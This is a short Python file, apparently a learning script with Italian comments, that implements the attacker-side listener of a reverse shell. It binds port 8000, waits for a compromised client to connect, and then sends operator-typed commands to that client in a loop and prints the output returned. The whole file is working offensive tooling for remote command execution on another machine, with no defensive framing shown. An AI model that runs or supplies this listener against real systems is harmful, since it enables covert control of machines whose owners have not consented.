#reverse_shell_server

from socket import *

serverPort = 8000
serverSocket = socket(AF_INET, SOCK_STREAM)
serverSocket.setsockopt(SOL_SOCKET, SO_REUSEADDR, 1)
serverSocket.bind(('', serverPort))
serverSocket.listen(1)
print("Attacker box listening and awaiting instructions")

# Accetta una connessione in entrata
connectionSocket, addr = serverSocket.accept()
print("Thanks for connecting to me " + str(addr))

# Riceve il messaggio iniziale dalla connessione
message = connectionSocket.recv(1024).decode()
print(message)

command = ""
while command != "exit":
    command = input("Please enter a command: ")

    # Controlla se la connessione è ancora attiva
    if command == "exit":
        break

    # Invia il comando al client
    connectionSocket.send(command.encode())

    # Riceve la risposta dal client
    try:
        message = connectionSocket.recv(2048).decode()
        print(message)
    except Exception as e:
        print("Errore nella ricezione del messaggio: ", e)
        break